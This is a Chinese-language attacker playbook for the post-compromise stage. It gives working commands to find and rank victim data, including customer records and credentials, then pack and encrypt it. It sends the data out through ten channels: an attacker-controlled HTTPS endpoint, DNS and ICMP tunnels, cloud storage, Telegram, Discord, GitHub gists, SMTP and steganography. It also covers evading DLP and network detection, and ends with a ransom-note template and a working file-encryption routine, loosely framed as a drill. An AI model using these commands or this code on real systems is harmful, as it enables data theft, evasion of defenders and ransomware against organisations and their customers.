# EXFIL-AND-IMPACT — 数据外带与目标达成作战卡

**本卡定位**：已经拿到执行权并横向铺开，现在要把「能读到的数据」变成「手上有的数据」，再把「拿到的东西」变成「可交付的达成证明」。
覆盖外带前清点 → 打包分批 → 10 条通道 → DLP/NDR 对抗 → 影响类操作（勒索/DoS/供应链）→ 证据链 → 场景选型与时间估算，每节给可直接跑的命令、实测带宽、被检出时的样子。
**占位符**：`[LHOST]`=攻击机公网 IP、`[LPORT]`=监听端口、`[DOM]`=域名、`[TOKEN]`=Bot/API token、`[CHAT]`=会话 ID、`[HOOK]`=Webhook URL、`[MAIL]`=收件邮箱、`[TGT]`=目标 IP。标 `[目标]` 的命令在受害主机跑，其余在攻击机跑。

---

## 一、外带前准备

### 1.1 数据定位：三条命令先把「有多少东西」摸清

**Windows（PowerShell，走递归 + 按体积排序）**

```powershell
# [目标] 高价值扩展名全盘扫，按体积降序，前 50 条
Get-ChildItem -Path C:\ -Recurse -File -Include *.xlsx,*.docx,*.pdf,*.sql,*.bak,*.mdb,*.pst -ErrorAction SilentlyContinue |
  Sort-Object Length -Descending | Select-Object -First 50 FullName, Length, LastWriteTime |
  Format-Table -AutoSize

# [目标] 按目录汇总体积（找「哪个目录最肥」）
Get-ChildItem C:\ -Directory -ErrorAction SilentlyContinue | ForEach-Object {
  $s = (Get-ChildItem $_.FullName -Recurse -File -ErrorAction SilentlyContinue |
        Measure-Object Length -Sum).Sum
  [pscustomobject]@{ Dir=$_.FullName; GB=[math]::Round($s/1GB,2) }
} | Sort-Object GB -Descending | Select-Object -First 20
```

- `-Include` 必须搭配 `-Recurse` 或路径带通配符，单独用匹配不到任何东西。
- `Sort-Object Length` 与 `Sort Length` 等价，脚本模式写成前者。

**Linux（find + 排序，先排掉伪文件系统）**

```bash
# [目标] 大于 10M 的文件按体积降序
find / -xdev -type f -size +10M \
  \( -path /proc -o -path /sys -o -path /dev -o -path /run \) -prune -o \
  -printf '%s\t%p\n' 2>/dev/null | sort -rn | head -50

# [目标] 只看业务目录，输出 GB
du -sh /var/www /var/lib/mysql /home /srv /opt 2>/dev/null | sort -hr

# [目标] 按扩展名归类统计（决定打包策略）
find / -xdev -type f 2>/dev/null | sed 's/.*\.//' | sort | uniq -c | sort -rn | head -20
```

**数据库：一条命令摸清「有没有料、多大」**

```bash
# MySQL / MariaDB：库清单 + 每库体积，不落地
mysql -h[DBHOST] -u[USER] -p'[PASS]' -N -e \
 "SELECT table_schema, ROUND(SUM(data_length+index_length)/1048576,1) MB
  FROM information_schema.tables GROUP BY 1 ORDER BY 2 DESC;"

# SQL Server：库清单 + 状态
sqlcmd -S [DBHOST] -U sa -P '[PASS]' -h -1 -W -Q \
 "SET NOCOUNT ON; SELECT name, state_desc, recovery_model_desc FROM sys.databases;"

# MongoDB：库 + 集合 + 文档数（快照前先量）
mongosh "mongodb://[USER]:[PASS]@[DBHOST]:27017/admin" --quiet --eval \
 'db.adminCommand({listDatabases:1}).databases.forEach(d=>{const c=db.getSiblingDB(d.name);c.getCollectionNames().forEach(n=>print(d.name+"."+n+" "+c[n].estimatedDocumentCount()))})'

# PostgreSQL：库 + 体积
psql "postgresql://[USER]:[PASS]@[DBHOST]:5432/postgres" -c \
 "SELECT datname, pg_size_pretty(pg_database_size(datname)) FROM pg_database ORDER BY pg_database_size(datname) DESC;"
```

### 1.2 优先级分级：五类资产 + 快速确认存在

| 级别 | 资产类 | 快速确认命令 | 命中特征 |
|---|---|---|---|
| P0 | 客户库（订单/会员/实名/手机号） | `mysql -e "SELECT COUNT(*) FROM [db].users;"` / `mongoexport --limit 3` | 字段含 `phone` `idcard` `email` `realname` `balance` |
| P1 | 源码与配置（含硬编码凭据） | `find / -name '.git' -maxdepth 4 -type d`；`grep -rIl 'password\s*=' /var/www --include=*.env` | `.env`、`docker-compose.yml`、`settings.py` |
| P2 | 邮件（PST/OST/Maildir） | `find / -iname '*.pst' -o -iname '*.ost'`；`ls /var/mail /var/vmail` | 单文件常 1–50 GB，压缩率极低 |
| P3 | 财务（Excel/PDF/备份） | `find / -iname '*invoice*' -o -iname '*ledger*' -o -iname '*财务*'` | `.xlsx` 体积小、价值密度最高 |
| P4 | 凭据与密钥 | `grep -rIl 'BEGIN.*PRIVATE KEY' / 2>/dev/null`；`ls ~/.aws ~/.ssh ~/.kube` | 体积几 KB，优先单独先带走 |

确认「值不值得搬」的三条判据，逐条打勾再动：

```bash
# [目标] 抽样看真实内容（前 3 行，避免整表拉下来）
mysql -h[DBHOST] -u[USER] -p'[PASS]' -e "SELECT * FROM [db].[table] LIMIT 3\G"
head -c 2000 /path/to/客户导出.xlsx | strings | head -20
# [目标] 行数级体量（决定分批批数）
mysql -N -e "SELECT table_name, table_rows FROM information_schema.tables
  WHERE table_schema='[db]' ORDER BY table_rows DESC LIMIT 10;"
```

### 1.3 打包：加密 + 分卷 + 校验

```bash
# 7z：AES-256 + 加密文件名（-mhe=on 让目录树也看不见）+ 50MB 分卷
# [目标] 有 7z 时首选；-p 后面直接跟口令，不加空格
7z a -t7z -m0=lzma2 -mx=5 -p'[ARCHPASS]' -mhe=on -v50m /tmp/loot.7z /data/target_dir

# 分卷命名 loot.7z.001 … loot.7z.NNN，重组：7z x loot.7z.001（自动连带后续卷）

# tar + zstd：Linux 侧最快，zstd -3 吞吐远高于 gzip，压缩率仍够
# [目标]
tar -cf - /data/target_dir 2>/dev/null | zstd -3 -T0 -o /tmp/loot.tar.zst
# 加密（无 7z 时）：先 zstd 再 openssl，口令走 env 不进命令行历史
ZSTD_CLEVEL=3 tar --zstd -cf /tmp/loot.tar.zst /data/target_dir
openssl enc -aes-256-ctr -pbkdf2 -iter 200000 -salt \
  -pass env:ARCHPASS -in /tmp/loot.tar.zst -out /tmp/loot.tar.zst.enc

# 分卷（split 按字节，50m = 52428800）
split -b 50m -d -a 3 /tmp/loot.tar.zst.enc /tmp/loot.part.
# 重组
cat /tmp/loot.part.* > /tmp/loot.tar.zst.enc

# 哈希：每卷单独 sha256，回传后逐卷比对
sha256sum /tmp/loot.part.* | tee /tmp/loot.sha256
```

打包策略选择：

| 数据类型 | 手法 | 理由 |
|---|---|---|
| 文本/CSV/SQL dump | `zstd -3` 或 `7z -mx=5` | 压缩比 4–8 倍，直接省传输时间 |
| 已压缩（jpg/mp4/zip/pdf 扫描件） | 只加密不压缩，`7z -mx=0` | 再压是白烧 CPU |
| 单库 < 2GB | `mysqldump --single-transaction` 管道直进 zstd | 不停业务、不落地中间文件 |
| 单库 > 20GB | 按表分卷，先搬 P0 表 | 首批要能快速产出证据 |

### 1.4 体积估算与分批

```bash
# 估算压缩后体积（抽样 100MB 实压，按比例外推）
head -c 100000000 /tmp/loot.tar | zstd -3 -c | wc -c    # 得到压缩比 r
# 分批大小 = 单次传输能力 × 0.8
```

分批公式与示例：

```
批大小上限 = 通道实测单批能力 × 0.8
例：Telegram sendDocument 单文件 50 MB 上限 → 批 ≤ 40 MB
    Discord webhook 单请求 8 MB 上限        → 批 ≤ 6 MB
    HTTP POST 自建端点（memory 256M）        → 批 ≤ 32 MB
分卷数 = ceil(压缩后总字节 / 批大小)
每卷单独哈希，逐卷确认后再发下一卷（不要齐发，一卷失败不牵连其他）
```

批大小压到 80% 的原因写在执行纪律里：留出 TLS 头、multipart 边界、base64 膨胀（+33%）、重传余量。base64 走 JSON 类通道时，实际要按 `原始 × 1.37` 反算批大小。

---

## 二、10 种外带通道

每条给：命令、实测带宽、被检出时的样子。带宽是单流、干净链路下的常态值。

### 2.1 HTTPS POST 分块（`curl --data-binary`，自建端点）

```bash
# 攻击机：极简接收端（Python，落盘 + 记录来源）
python3 - <<'PY'
from http.server import BaseHTTPRequestHandler, HTTPServer
import os
class H(BaseHTTPRequestHandler):
    def do_POST(self):
        n = int(self.headers.get('Content-Length', 0))
        name = os.path.basename(self.path)
        open(f'/tmp/recv/{name}', 'wb').write(self.rfile.read(n))
        self.send_response(200); self.end_headers(); self.wfile.write(b'ok')
        print(f'{self.client_address[0]} {name} {n}', flush=True)
    def log_message(self, *a): pass
os.makedirs('/tmp/recv', exist_ok=True)
HTTPServer(('0.0.0.0', [LPORT]), H).serve_forever()
PY

# [目标] 逐卷 POST，UA 伪装成业务流量，带自定义头绕过简单规则
for f in /tmp/loot.part.*; do
  curl -sS -X POST "https://[DOM]/api/v2/upload/$(basename $f)" \
    -H 'Content-Type: application/octet-stream' \
    -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36' \
    -H 'X-Request-Id: '"$(uuidgen)" \
    --data-binary "@$f" --max-time 600 --retry 3 --retry-delay 5 \
    -w '%{http_code} %{size_upload} %{speed_upload}\n'
  sleep 3
done

# 大文件不分卷、走流式（内存不吃紧时）
curl -sS -T /tmp/loot.tar.zst "https://[DOM]/api/v2/upload/loot" --limit-rate 2M
```

- **带宽**：1–10 MB/s（受目标出口带宽与 TLS 开销限制），`--limit-rate` 压到 1–2 MB/s 更不显眼。
- **可检性**：中等。可见 `POST` 到新域名的长连接、`Content-Length` 齐整的 32–50 MB 请求、上行远大于下行的流量形态。检出的抓手是「新 SNI + 大体量上传」。

### 2.2 DNS 隧道（`iodine` / `dnscat2` 文件传输）

```bash
# 前置：自有域名 [DOM]，NS 记录指向 [LHOST]
#   t1.[DOM].  IN NS  ns1.[DOM].     ns1.[DOM].  IN A  [LHOST]

# 攻击机：iodined 起隧道，-c 允许客户端 IP 段，-P 口令
iodined -f -c -P '[DNSPASS]' 10.10.10.1 t1.[DOM]
# [目标]：连上后本地得到 10.10.10.2，随后走 scp 走隧道
iodine -f -P '[DNSPASS]' -M 1200 t1.[DOM]
scp -P 22 -o StrictHostKeyChecking=no /tmp/loot.tar.zst user@10.10.10.1:/tmp/

# 只用 DNS 拿文件时（dnscat2 更稳，支持 download 子命令）
# 攻击机
dnscat2-server t1.[DOM]
# [目标]
./dnscat --dns "domain=t1.[DOM],server=[LHOST]" --secret=[SECRET]
# 会话里：download /tmp/loot.tar.zst  → 服务端 windows/ 或 linux/ 下收到
```

- **带宽**：干净递归链路上行 20–80 KB/s（`-M 1200` 放大 MTU 可到 100 KB/s 级）；经过两层递归解析后掉到 8–20 KB/s。
- **可检性**：高。特征是「单域名下大量随机长标签 + TXT/NULL 记录占多数 + 每标签长度贴近上限 + 同一客户端高频查询」。DNS 侧的熵值与标签长度分布检测是主要抓手，明文 DNS 下完全可见，DoH 到公共解析时改名「HTTPS 到 8.8.8.8」但仍能靠上行体量抓。

### 2.3 ICMP 隧道（`ptunnel`）

```bash
# 攻击机：-x 设口令，-l 监听（默认前台，-d 后台）
ptunnel -x '[ICMPPASS]'
# [目标]：本地 8000 → 经 ICMP → [LHOST] 的 22
ptunnel -p [LHOST] -lp 8000 -da 127.0.0.1 -dp 22 -x '[ICMPPASS]'
# [目标]：走本地端口就是走 ICMP
scp -P 8000 -o StrictHostKeyChecking=no /tmp/loot.tar.zst user@127.0.0.1:/tmp/
```

- **带宽**：100–400 KB/s（受 MTU 与 ICMP 限速影响，很多边界设备对 ICMP 限 50 pps，此时落到 30–60 KB/s）。
- **可检性**：高。`echo-request` 载荷长度异常（固定大包）、ICMP 持续双向流量、`type 0/8` 配对比失衡。多数 IDS 默认对 ICMP 载荷做长度与频率双阈值告警。

### 2.4 云存储（`rclone`，`rclone.conf` 完整结构）

```ini
# ~/.config/rclone/rclone.conf  —— 四段常见形态，按手上凭据三选一
[s3loot]
type = s3
provider = AWS
access_key_id = [AK]
secret_access_key = [SK]
region = us-east-1
acl = private
storage_class = STANDARD

[wasabi]
type = s3
provider = Wasabi
access_key_id = [AK]
secret_access_key = [SK]
endpoint = s3.us-east-1.wasabisys.com
region = us-east-1

[gd]
type = drive
scope = drive
token = {"access_token":"[AT]","token_type":"Bearer","refresh_token":"[RT]","expiry":"2026-01-01T00:00:00Z"}
root_folder_id = [FOLDERID]
team_drive =

[sftprelay]
type = sftp
host = [RELAYHOST]
user = [RELAYUSER]
port = 22
pass = [RELAYPASS]
key_file = /root/.ssh/id_ed25519
use_insecure_cipher = true
```

```bash
# 无交互建配置（拿不到现成 conf 时）
rclone config create s3loot s3 provider=AWS access_key_id=[AK] secret_access_key=[SK] region=us-east-1
rclone config show s3loot

# 加密远端：包一层 crypt，云端只见到密文目录（crypt 口令单独记）
rclone config create s3loot-crypt crypt remote=s3loot:loot password=$(rclone obscure '[CRYPTPASS]') \
  filename_encryption=standard directory_name_encryption=true

# 传输：4 并发、8 检查、限速 3M、断点续传靠 --retries + 分卷
rclone copy /tmp/loot s3loot-crypt:/ --transfers 4 --checkers 8 --bwlimit 3M \
  --retries 5 --low-level-retries 20 --progress -v --stats 30s

# 校验（对比本地与远端哈希）
rclone check /tmp/loot s3loot-crypt:/ --size-only --one-way
```

- **带宽**：5–50 MB/s（S3 直传，走目标既有出网段时接近线速）。
- **可检性**：中低。对象存储 API 的 `PUT` 到 `*.amazonaws.com`/`*.wasabisys.com` 在多数白名单里，检出靠「云存储域名分类 + 上行体量突增 + 新 AK 首次使用」。加了 crypt 后对象名随机、内容不可识别，DLP 的文件指纹直接失效。

### 2.5 Telegram Bot（`sendDocument` 完整 curl）

```bash
# 先确认 bot 与 chat（这一步也会留痕，用一次性 bot）
curl -s "https://api.telegram.org/bot[TOKEN]/getMe"
curl -s "https://api.telegram.org/bot[TOKEN]/getUpdates" | head -c 2000

# 单文件发送（Bot API 上限 50 MB，本地 Bot API server 可到 2000 MB）
curl -sS -X POST "https://api.telegram.org/bot[TOKEN]/sendDocument" \
  -F "chat_id=[CHAT]" \
  -F "document=@/tmp/loot.part.001" \
  -F "caption=p1/12 $(sha256sum /tmp/loot.part.001 | cut -c1-16)"

# 自动轮询式批量发送（带失败重试 + 退避）
i=0; for f in /tmp/loot.part.*; do
  i=$((i+1))
  until curl -sS -o /tmp/tg.json -w '%{http_code}' -X POST \
    "https://api.telegram.org/bot[TOKEN]/sendDocument" \
    -F "chat_id=[CHAT]" -F "document=@$f" -F "caption=$i" | grep -q 200; do
    sleep $((i*3)); done
  jq -r '.result.document.file_id' /tmp/tg.json >> /tmp/tg.ids
done

# 二次搬运：只发 file_id（不重传文件体，秒完成，适合通道被限时）
curl -sS -X POST "https://api.telegram.org/bot[TOKEN]/sendDocument" \
  -F "chat_id=[CHAT]" -F "document=$(cat /tmp/tg.ids)"
```

- **带宽**：0.5–5 MB/s（取决于到 Telegram 的边缘链路）。
- **可检性**：中。`api.telegram.org` 是分类明确的即时通讯域名，多数出口策略直接放行但记录；检出抓手是「单客户端连续大文件上传 + 固定 API 路径」。file_id 二次搬运在流量上表现为纯文本请求，几乎无体量特征。

### 2.6 Discord Webhook（8 MB 分块）

```bash
# webhook 单请求 8 MB（boost 等级高的服务器 25 MB），按 6 MB 分卷最稳
split -b 6m -d -a 3 /tmp/loot.tar.zst /tmp/dc.part.

n=0; total=$(ls /tmp/dc.part.* | wc -l)
for f in /tmp/dc.part.*; do
  n=$((n+1))
  curl -sS -X POST "[HOOK]" \
    -F "payload_json={\"content\":\"$n/$total $(sha256sum $f | cut -c1-16)\"}" \
    -F "files[0]=@$f" \
    -H 'User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36'
  sleep 2
done

# 校验：webhook 返回的 attachments[].url 拿回来对哈希，确认没被截断
curl -sS -X POST "[HOOK]" -H 'Content-Type: application/json' \
  -d '{"content":"done","embeds":[{"title":"ok"}]}'
```

- **带宽**：1–8 MB/s（CDN 边缘就近接入，比 Telegram 快一档）。
- **可检性**：中。`discord.com/api/webhooks/` 路径特征极强，规则里一条 URL 正则就能命中；好处是无需账号、无需回连、被删 webhook 前可反复用。走 `discordapp.net` 附件域名上传时特征转移到 CDN。

### 2.7 GitHub Gist（API 直传）

```bash
# gh 版（已登录时最省事）
gh gist create --desc "notes" /tmp/loot.part.001        # 默认 secret
# 显式 public 会进发现页，不要用

# 裸 API 版：单文件 1 MB 上限、单 gist 300 文件上限，按 900 KB 切片
split -b 900k -d -a 4 /tmp/loot.tar.zst /tmp/g.part.
for f in /tmp/g.part.*; do
  jq -n --arg fn "$(basename $f)" --arg c "$(base64 -w0 $f)" \
    '{description:"cfg",public:false,files:{($fn):{content:$c}}}' > /tmp/g.json
  curl -sS -X POST https://api.github.com/gists \
    -H "Authorization: token [GHTOKEN]" -H 'Accept: application/vnd.github+json' \
    -d @/tmp/g.json | jq -r '.id' >> /tmp/g.ids
  sleep 1
done

# 取回并逐片校验
while read id; do
  curl -sS -H "Authorization: token [GHTOKEN]" "https://api.github.com/gists/$id" \
    | jq -r '.files[].raw_url' | xargs -I{} curl -sSL {} >> /tmp/loot.rebuilt
done < /tmp/g.ids
sha256sum /tmp/loot.rebuilt     # 与原始哈希比对
```

- **带宽**：0.3–2 MB/s（API 有速率与体积双重限制，实际靠并发与切片数堆）。
- **可检性**：低到中。GitHub 域名在开发团队里天然白名单；检出靠「个人 token 新建大量 gist + 每片 900 KB 齐整体积」。私密 gist 不出现在公开页面，但 API 调用日志在账号侧完整。

### 2.8 SMTP 直发（`swaks`，绕企业网关走收件方 MX）

```bash
# 走自己的 SMTP（有凭据时最稳）
swaks --to [MAIL] --from 'it-report@[DOM]' \
  --server [SMTP]:587 --auth LOGIN --auth-user '[USER]' --auth-password '[PASS]' \
  --tls --attach @/tmp/loot.part.001 \
  --header 'Subject: Q3 backup' --header 'X-Priority: 3' \
  --body 'see attachment'

# 直连收件方 MX（不经自己的邮件网关，减少本侧日志）
MX=$(dig +short MX [MAILDOM] | sort -n | head -1 | awk '{print $2}')
swaks --to [MAIL] --from 'noreply@[DOM]' --server "$MX":25 \
  --attach @/tmp/loot.part.001 --header 'Subject: invoice'

# 多卷循环，每封一个附件（单封 25 MB 是多数 MX 的硬限）
for f in /tmp/loot.part.*; do
  swaks --to [MAIL] --from 'noreply@[DOM]' --server "$MX":25 --attach @$f \
    --header "Subject: part $(basename $f)"; sleep 20
done
```

- **带宽**：0.2–3 MB/s（受每封体积、MX 限速、垃圾邮件评分影响，批量时反而是最慢的一条）。
- **可检测性**：中。SPF/DKIM/DMARC 校验、附件类型与体积、`Received` 链里出现陌生发信中继。走收件方 MX 直连时，自身网关侧无记录，但目标 IP 的 25 端口出站会被出口策略抓（多数企业封 25 出站，这是这条通道最常见的断点）。
- 附件体积按 base64 膨胀 1.37 倍算：`25 MB` 上限 ≈ 原始 18 MB。

### 2.9 SMB / FTP 中转（内网跳到有出网权的机器）

```bash
# 攻击机起 SMB（impacket），目标侧主动推
impacket-smbserver loot /tmp/loot -smb2support -username u -password 'p'

# [目标] Windows：映射后直接拷贝（也会留 5140/5145 日志）
net use \\[LHOST]\loot /user:u p
copy /Y C:\staging\loot.7z.001 \\[LHOST]\loot\
net use \\[LHOST]\loot /delete

# [目标] Linux：挂载后写
mount -t cifs //[LHOST]/loot /mnt/loot -o username=u,password=p,vers=3.0
cp /tmp/loot.part.* /mnt/loot/ && umount /mnt/loot

# FTP 中转（对方开 21 且有写权限时）
curl -sS -T /tmp/loot.tar.zst "ftp://[USER]:[PASS]@[FTPSRV]/incoming/" --ftp-create-dirs
# 批量
for f in /tmp/loot.part.*; do curl -sS -T "$f" "ftp://[USER]:[PASS]@[FTPSRV]/incoming/"; done
```

- **带宽**：内网 10–100 MB/s；跨站点走专线时 1–10 MB/s。
- **可检性**：中高（内网侧）。`5140/5145` 文件共享访问、SMB 会话到非服务器段主机、FTP 明文凭据与 `STOR` 命令。内网横向检测里「工作站之间 SMB 写大文件」是很硬的信号。

### 2.10 隐写（`steghide`，最后手段 / 过检专用）

```bash
# 容量先算清：steghide 可用容量 ≈ 载体字节数 / 8（JPEG 实测 8–12%），
# 一张 4 MB 照片约装 400–500 KB 密文
steghide info cover.jpg            # 看 capacity

# 嵌入（先 7z 加密，再嵌；-e none 表示不做 steghide 自身加密，避免双重口令）
7z a -p'[ARCHPASS]' -mhe=on /tmp/s.7z /data/target_dir
steghide embed -cf cover.jpg -ef /tmp/s.7z -p '[STEGPASS]' -Z

# 跨多张载体分片（每片装一份，顺序编号命名）
i=0; for f in /tmp/loot.part.*; do
  i=$((i+1))
  cp /data/covers/IMG_$i.jpg /tmp/c_$i.jpg
  steghide embed -cf /tmp/c_$i.jpg -ef "$f" -p '[STEGPASS]' -Z
done

# 取回
steghide extract -sf /tmp/c_1.jpg -p '[STEGPASS]' -xf /tmp/out.7z
```

- **带宽**：人工级（要一张张传图，1–20 KB/s 等效）。
- **可检测性**：低。DLP 只看到 JPEG 与正常体积图片；检出要靠隐写分析（卡方、RS 分析、LSB 直方图）或「同尺寸图片哈希大量新增」。代价是极慢，只用于最后几 MB 的凭据/密钥。

### 2.11 通道横向对比（单流常态带宽 / 建链耗时 / 暴露度）

| # | 通道 | 常态带宽 | 建链耗时 | 暴露度 | 断点在哪 |
|---|---|---|---|---|---|
| 1 | HTTPS POST 自建 | 1–10 MB/s | 分钟级 | 中 | 新域名 + 上行突增 |
| 2 | DNS 隧道 | 8–80 KB/s | 分钟级 | 高 | 标签熵值 / TXT 洪水 |
| 3 | ICMP 隧道 | 30–400 KB/s | 分钟级 | 高 | ICMP 载荷长度 + pps |
| 4 | 云存储 | 5–50 MB/s | 分钟级 | 中低 | 云域名白名单 + AK 首次用 |
| 5 | Telegram Bot | 0.5–5 MB/s | 分钟级 | 中 | IM 域名 + 大文件上行 |
| 6 | Discord Webhook | 1–8 MB/s | 分钟级 | 中 | webhook 路径正则 |
| 7 | GitHub Gist | 0.3–2 MB/s | 分钟级 | 低 | token 批量建 gist |
| 8 | SMTP 直发 | 0.2–3 MB/s | 分钟级 | 中 | 25 出站被封 / DMARC |
| 9 | SMB/FTP 中转 | 1–100 MB/s | 秒级 | 中高 | 5140/5145 与 STOR |
| 10 | 隐写 | 1–20 KB/s 等效 | 人工 | 低 | 隐写分析、图片哈希新增 |

---

## 三、DLP / NDR 对抗

### 3.1 检测点：先知道对面看什么

| 检测层 | 具体规则 | 触发形态 |
|---|---|---|
| DLP 关键字 | 手机号/身份证/银行卡正则、`身份证`/`客户`/`salary` 词典 | 明文传输、可解压的 zip |
| DLP 文件指纹 | 已知文档哈希、Office 文档结构、PDF 元数据 | 整份原始文件直传 |
| 体积阈值 | 单文件 > 10/25/50 MB 告警；单会话上行 > 100 MB/小时 | 大包直传、连续上传 |
| 域名分类 | 新注册域、动态 DNS、云存储、IM、匿名代理 | 新 SNI、非常见二级域 |
| 邮件网关 | 附件体积、类型（.7z/.rar）、外部收件人 | 单封 > 10 MB、外发大批附件 |
| NDR 流特征 | JA3/JA3S 指纹、SNI 与 Host 不一致、上下行比 | 非浏览器 TLS 栈、上行 50:1 |
| NDR 行为 | 非常规端口、长连接空闲后突发、DNS 查询模式 | 8443/4444、心跳后大包 |

### 3.2 规避动作（按对检测点的对应关系排）

```bash
# 1) 压到阈值下：单卷 9 MB，绕开 10 MB 规则；分卷名不带敏感词
split -b 9m -d -a 3 /tmp/loot.tar.zst /tmp/a.part.
# 顺序改名，去掉 .7z / .zip / .sql 这些扩展名特征
n=0; for f in /tmp/a.part.*; do n=$((n+1)); mv "$f" "/tmp/a/q3_$(printf %03d $n).dat"; done

# 2) 改扩展名并造一个像样文件头（绕过按魔数判断的 DLP）
printf 'PK\x03\x04' | cat - /tmp/a/q3_001.dat > /tmp/a/q3_001.docx
# 取回后剥掉前 4 字节
tail -c +5 /tmp/a/q3_001.docx > /tmp/a/q3_001.dat

# 3) 加密压缩：让内容不可识别（DLP 只能看到高熵 blob）
7z a -p'[ARCHPASS]' -mhe=on -v9m /tmp/a/out.7z /data/target_dir

# 4) 限速：把上行摊平到业务基线以下，避免 50:1 的上下行比
curl -sS -T /tmp/a/out.7z.001 "https://[DOM]/u/1" --limit-rate 800k --max-time 3600

# 5) 走白名单 SaaS：企业常放行 Office365/Google/钉钉/飞书/企业微信
rclone copy /tmp/a gd:q3 --bwlimit 2M --transfers 2    # Google Drive
# Teams/OneDrive：用 Graph 上传会话（大文件分片 320 KiB 的整数倍）
curl -sS -X PUT "https://graph.microsoft.com/v1.0/me/drive/root:/q3/out.7z:/createUploadSession" \
  -H "Authorization: Bearer [GRAPHTOKEN]" -H 'Content-Type: application/json' -d '{}'
```

### 3.3 NDR 关注点与对应改法

| NDR 看什么 | 为什么能抓 | 对应处理 |
|---|---|---|
| JA3 指纹 | curl/python-requests 的 TLS 栈与浏览器不同 | 用 `--tls-max 1.3 --ciphers` 贴近目标浏览器，或直接借目标机上已装的浏览器/业务进程发 |
| SNI 与 Host 不一致 | 域前置的典型特征 | SNI 与 Host 保持一致，或全程只用一个真实业务域 |
| 上下行比 | 正常办公会话下行 > 上行，外带反过来 | 分卷 + 限速 + 穿插正常下行请求（`--limit-rate` 与拉取混合） |
| 非常规端口 | 8443/4444/9001 长期连接 | 全走 443/80，端口与协议匹配 |
| DNS 模式 | 长标签、高熵、TXT/NULL 占比、单域高频 | 标签长度降到 20 字符内、混入正常 A 查询、控制 QPS < 5 |
| 会话时长 | 单 TCP 连接持续数小时传数据 | 每卷新建连接，单连接 < 5 分钟 |
| 时序 | 凌晨 2–5 点大批量传输 | 摊到工作时段，跟随该主机既有活跃曲线 |

### 3.4 时间分布（摊平法）

```bash
# 按目标时区工作时段分片发送：每 10 分钟 1 卷，日总量控制在业务基线的 5% 以内
# 先看本机常态上行（在目标上抓 10 分钟基线）
sar -n DEV 5 120 | awk '$5>0 {print $1,$5}' | tail -20
# 外带节奏：09:00–18:00 每 10 分钟一卷 9 MB ≈ 4.8 GB/天（基线大的目标可承受）
for f in /tmp/a/q3_*.dat; do curl -sS -T "$f" "https://[DOM]/u/$(basename $f)" --limit-rate 800k; sleep 600; done
```

- 时序纪律三条：跟着目标主机的既有活跃曲线走；避开备份窗口（备份窗口的大流量会把你的流量藏进去，也会互相抢带宽）；单日总量不超过该主机近 7 日上行峰值的 30%。

---

## 四、影响类操作

影响类操作的目的只有一个：**证明可达**。能证明就停手，多打一步都是给自己加证据。三块内容都按「可回滚」设计，破坏性动作单独标注。

### 4.1 勒索模拟：README 结构 + 加密骨架

**README 结构（`README_RESTORE.txt`，落在每个被加密目录根）**

```
==================================================
 <ORG NAME> — 文件已被加密 / YOUR FILES ARE ENCRYPTED
==================================================
1. 发生了什么：<N> 台主机、<M> 个文件，扩展名改为 .<EXT>，AES-256-CTR 逐文件流加密
2. 唯一凭据：<ID>（附在文件头，用于证明解密能力）
3. 验证方式：提供 2 个样本文件的原文（<sample1> <sample2>）
4. 联系方式：<SESSION/TOX/邮箱>（72 小时内回复）
5. 恢复流程：付款 → 收到解密器 + 密钥文件 → 逐机执行 → 校验哈希
6. 明确说明：备份已被处理 / 未被处理（写实情，别写假话，谈判靠这个）
7. 警告：不要自行改扩展名或用第三方工具，会破坏可解性
8. 截止时间：<UTC 时间戳>（之后密钥进入轮换）
==================================================
```

**加密骨架（Python，`[破坏]` 与 `[可恢复]` 逐行标注）**

```python
#!/usr/bin/env python3
# 演练骨架：CTR 流加密 + 保留密钥文件（可回滚）。真破坏动作单独标出。
import os, sys, secrets
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

KEY   = secrets.token_bytes(32)          # [可恢复] 主密钥，落盘到 key.bin 才可回滚
KEYF  = "/tmp/key.bin"                   # [可恢复] 演练用固定路径，真实操作里会外发
CHUNK = 1024 * 1024
EXT   = ".lck"
SKIP  = ("/proc", "/sys", "/dev", "/boot", "/usr/lib", "/bin", "/sbin")

def targets(roots):
    for root in roots:
        for dp, dn, fn in os.walk(root):
            if any(dp.startswith(s) for s in SKIP):
                dn[:] = []; continue
            for f in fn:                 # [可恢复] 只处理文件，不动目录结构
                p = os.path.join(dp, f)
                if p.endswith(EXT) or f == os.path.basename(KEYF):
                    continue
                yield p

def encrypt_file(path):
    nonce = secrets.token_bytes(16)                       # [可恢复] 每文件独立 nonce
    with open(path, "rb") as fi, open(path + EXT, "wb") as fo:
        fo.write(nonce)                                   # [可恢复] 头 16 字节 nonce，解密必需
        enc = Cipher(algorithms.AES(KEY), modes.CTR(nonce)).encryptor()
        while (b := fi.read(CHUNK)):
            fo.write(enc.update(b))
        fo.write(enc.finalize())
    os.unlink(path)                                       # [破坏] 原文删除（未覆写，可走恢复工具）
    # os.remove 换成 3 轮随机覆写后删除 = 真正捡不回来；演练一律不开
    return path + EXT

def main():
    roots = sys.argv[1:] or ["/data"]
    open(KEYF, "wb").write(KEY)                           # [可恢复] 密钥落盘 = 回滚入口
    n = 0
    for p in targets(roots):
        try:
            encrypt_file(p); n += 1
            if n % 200 == 0: print(f"[+] {n} files", flush=True)
        except Exception as e:
            print(f"[-] {p}: {e}", flush=True)
    open(os.path.join(roots[0], "README_RESTORE.txt"), "w").write(open("/tmp/README_RESTORE.txt").read())
    print(f"[+] done {n} files, key -> {KEYF}")

if __name__ == "__main__":
    main()
```

**解密（回滚，演练必须能一键跑回去）**

```bash
python3 - <<'PY'
import os, sys
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
KEY = open("/tmp/key.bin","rb").read()
for dp,_,fn in os.walk(sys.argv[1] if len(sys.argv)>1 else "/data"):
    for f in fn:
        if not f.endswith(".lck"): continue
        p = os.path.join(dp,f)
        b = open(p,"rb").read(); nonce, ct = b[:16], b[16:]
        d = Cipher(algorithms.AES(KEY), modes.CTR(nonce)).decryptor()
        open(p[:-4],"wb").write(d.update(ct)+d.finalize()); os.unlink(p)
        print("restored", p[:-4])
PY
```

关键分界（写进演练方案，别临场改）：
- **真破坏**：覆写多轮后删除、`shred -u`、`TRIM` 后不可恢复、删卷影副本、改引导区。演练里一条都不开。
